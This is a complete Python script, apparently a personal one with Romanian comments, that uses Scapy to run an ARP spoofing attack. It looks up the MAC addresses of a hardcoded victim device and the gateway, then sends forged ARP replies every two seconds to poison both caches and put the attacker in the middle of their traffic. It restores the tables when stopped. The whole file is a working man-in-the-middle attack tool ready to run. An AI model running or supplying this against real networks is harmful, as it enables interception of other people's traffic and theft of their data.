from scapy.all import conf, get_if_addr, get_if_hwaddr
from scapy.all import Ether, ARP, sendp, AsyncSniffer
import time

my_ip = get_if_addr(conf.iface)
my_mac = get_if_hwaddr(conf.iface)


def get_mac(ip):
    print(f"Attempting to find MAC for {ip}...")
    while True:
        sniffer = AsyncSniffer(filter="arp",
                               lfilter=lambda pkt: (
                                   pkt[ARP].op == 2 and
                                   pkt[ARP].psrc == ip and
                                   pkt[ARP].hwdst == my_mac and
                                   pkt[ARP].pdst == my_ip),
                               timeout=1)
        sniffer.start()
        packet = Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip)
        sendp(packet, verbose=False)
        sniffer.join()
        resp = sniffer.results

        if resp:
            print("Found")
            return resp[0][ARP].hwsrc
        else:
            print("Not responding. Retrying in 2 seconds...")
            time.sleep(2)


def spoof(target_ip, target_mac, spoof_ip):
    packet = Ether(dst=target_mac) / ARP(op=2, pdst=target_ip,
                                         hwdst=target_mac, psrc=spoof_ip)
    sendp(packet, verbose=False)


def restore(destination_ip, destination_mac, source_ip, source_mac):
    packet = Ether(dst=destination_mac) / ARP(op=2, pdst=destination_ip,
                                              hwdst=destination_mac,
                                              psrc=source_ip,
                                              hwsrc=source_mac)
    sendp(packet, count=4, verbose=False)


victim_ip = "192.168.0.139" # ip ul tel atacat
gateway_ip = "192.168.0.1"  # ip ul routerului
try:
    victim_mac = get_mac(victim_ip)
    gateway_mac = get_mac(gateway_ip)

    print("\nStarting ARP Spoofing attack...")
    while True:
        spoof(victim_ip, victim_mac, gateway_ip)
        spoof(gateway_ip, gateway_mac, victim_ip)
        time.sleep(2)
except KeyboardInterrupt:
    print("Attack stopped manually")
except Exception as e:
    print(f"An unexpected error occurred: {e}")
finally:
    restore(victim_ip, victim_mac, gateway_ip, gateway_mac)
    restore(gateway_ip, gateway_mac, victim_ip, victim_mac)
    print("Network restored")
